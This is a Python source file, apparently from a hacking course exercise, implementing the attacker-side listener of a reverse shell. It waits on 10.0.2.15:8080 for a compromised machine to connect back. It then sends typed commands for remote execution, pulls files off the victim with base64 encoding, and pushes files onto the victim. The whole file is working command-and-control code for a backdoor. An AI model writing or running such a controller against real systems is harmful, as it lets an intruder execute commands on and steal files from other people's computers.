import socket
import json
import base64

class SocketListener:
    def __init__(self, ip, port):
        listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((ip, port))
        listener.listen(1)
        print("[*] Listening...")
        self.my_connection, my_address = listener.accept()
        print("[+] Connection established from " + str(my_address))

    def json_send(self, data):
        json_data = json.dumps(data)
        self.my_connection.send(json_data.encode())

    def json_recv(self):
        json_data = ""
        while True:
            try:
                chunk = self.my_connection.recv(4096).decode()
                if not chunk:
                    continue
                json_data += chunk
                return json.loads(json_data)
            except ValueError:
                continue

    def command_execution(self, command_input):
        self.json_send(command_input)

        if command_input[0] == "quit":
            self.my_connection.close()
            exit()

        return self.json_recv()

    def save_file(self, path, content):
        content_bytes = base64.b64decode(content)  # base64 decode
        with open(path, "wb") as my_file:
            my_file.write(content_bytes)
        return "Download OK"  # sadece bu yazacak

    def get_file_content(self, path):
        with open(path, "rb") as my_file:
            return base64.b64encode(my_file.read()).decode()  # JSON uyumlu string

    def start_listener(self):
        while True:
            command_input = input("Enter command: ").split(" ")

            try:

                if command_input[0] == "upload":
                    my_file_content = self.get_file_content(command_input[1])
                    command_input.append(my_file_content)

                command_output = self.command_execution(command_input)

                if command_input[0] == "download" and "Error!" not in command_output:
                    command_output = self.save_file(command_input[1], command_output)

            except Exception:

                command_output = "Error!"

            print(command_output)


my_listener = SocketListener("10.0.2.15", 8080)
my_listener.start_listener()
